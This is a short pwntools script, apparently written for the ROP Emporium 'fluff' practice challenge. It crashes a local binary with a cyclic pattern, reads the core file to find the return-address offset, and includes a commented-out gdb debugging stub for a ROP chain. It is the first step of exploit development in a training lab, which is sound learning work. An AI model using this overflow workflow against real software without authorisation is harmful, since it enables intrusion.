from pwn import *

context.binary = elf = ELF('./fluff')

p = process()

p.sendline(cyclic(50, n=8))
p.wait()

core = p.corefile

print(f"RIP = {hex(core.rip)}")
print(f"RSP = {hex(core.rsp)}")

# Read the value that ret was trying to pop
crash = core.read(core.rsp, 8)

print(crash)
print(cyclic_find(crash, n=8))

"""
for debugging with gdb and tmux 
 debug rop chain
io = gdb.debug('./fluff', '''
               b pwnme
               c
               ''')
io.sendline(payload)

# keep the program alive
io.interactive()
"""